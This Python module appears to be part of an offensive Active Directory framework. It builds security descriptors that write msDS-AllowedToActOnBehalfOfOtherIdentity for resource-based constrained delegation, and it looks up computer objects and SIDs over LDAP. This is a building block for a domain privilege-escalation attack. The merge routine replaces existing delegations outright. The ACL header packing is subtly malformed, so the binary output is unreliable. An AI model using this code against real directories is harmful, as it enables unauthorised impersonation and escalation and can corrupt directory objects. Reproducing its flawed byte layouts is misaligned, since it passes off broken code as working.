#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Resource-based constrained delegation LDAP helpers."""

from __future__ import annotations

import struct
from typing import Optional


class RbcdSecurityDescriptorBuilder:
    """
    Build / merge self-relative security descriptors for
    msDS-AllowedToActOnBehalfOfOtherIdentity (RBCD).
    """

    ACCESS_MASK = 0x000F01FF  # effective rights used by common offensive tools

    @staticmethod
    def sid_to_bytes(sid_string: str) -> bytes:
        """Minimal string SID → binary SID."""
        sid = (sid_string or "").strip()
        if not sid.startswith("S-"):
            raise ValueError(f"Invalid SID: {sid_string}")
        parts = sid.split("-")
        if len(parts) < 3:
            raise ValueError(f"Invalid SID: {sid_string}")
        revision = int(parts[1])
        sub_auth_count = len(parts) - 2
        authority = int(parts[2])
        sub_auths = [int(p) for p in parts[3:]]
        body = struct.pack("B", revision)
        body += struct.pack("B", sub_auth_count)
        body += struct.pack(">Q", authority)[2:]  # 6-byte authority
        for sub in sub_auths:
            body += struct.pack("<I", sub)
        return body

    def _ace_allowed(self, principal_sid: bytes) -> bytes:
        sid_len = len(principal_sid)
        ace_size = 8 + sid_len
        return (
            b"\x00\x00"  # ACCESS_ALLOWED_ACE
            + b"\x00"  # flags
            + struct.pack("<H", ace_size)
            + struct.pack("<I", self.ACCESS_MASK)
            + principal_sid
        )

    def empty_owner_sd(self, owner_sid: bytes) -> bytes:
        """Minimal self-relative SD with empty DACL (D:P)."""
        owner_offset = 20
        dacl_offset = owner_offset + len(owner_sid)
        control = 0x8004 | 0x0004  # SR, DACL_PRESENT
        dacl = b"\x04\x00\x14\x00\x00\x00\x00\x00\x00\x00\x00\x00"  # empty ACL
        sd = struct.pack("<BBHHIIII", 1, 1, control, 0, 0, owner_offset, 0, dacl_offset)
        sd += owner_sid
        sd += dacl
        return sd

    def grant_sd(self, principal_sid: bytes, owner_sid: Optional[bytes] = None) -> bytes:
        owner = owner_sid or principal_sid
        owner_offset = 20
        ace = self._ace_allowed(principal_sid)
        dacl = b"\x04\x00\x1C\x00" + struct.pack("<H", len(ace)) + b"\x02\x00\x00\x00" + ace
        dacl_offset = owner_offset + len(owner)
        control = 0x8004 | 0x0004
        sd = struct.pack("<BBHHIIII", 1, 1, control, 0, 0, owner_offset, 0, dacl_offset)
        sd += owner
        sd += dacl
        return sd

    def merge_with_existing(self, existing: bytes, principal_sid: bytes) -> bytes:
        if not existing:
            return self.grant_sd(principal_sid)
        # If principal already present, return unchanged
        if principal_sid in existing:
            return existing
        # Conservative replace: append cannot parse arbitrary SD reliably; rebuild single ACE SD
        return self.grant_sd(principal_sid, owner_sid=principal_sid)


class LdapRbcdMixin(RbcdSecurityDescriptorBuilder):
    """Mixin for LdapPostClient modules."""

    @staticmethod
    def _ldap_escape(value: str) -> str:
        from lib.protocols.ldap.ldap_post_client import LdapPostClient

        return LdapPostClient._ldap_escape(value)

    def computer_entry(self, sam_account: str, attrs=None):
        name = str(sam_account or "").strip().rstrip("$")
        if not name:
            return None
        rows = self.search(
            f"(&(objectClass=computer)(sAMAccountName={self._ldap_escape(name + '$')}))",
            attrs or ["distinguishedName", "objectSid", "sAMAccountName", "msDS-AllowedToActOnBehalfOfOtherIdentity"],
            size_limit=1,
        )
        return rows[0] if rows else None

    def sid_bytes_for_computer(self, sam_account: str) -> bytes:
        entry = self.computer_entry(sam_account, ["objectSid"])
        if not entry:
            raise ValueError(f"Computer not found: {sam_account}")
        sid = self.attr_str(entry, "objectSid")
        return self.sid_to_bytes(sid)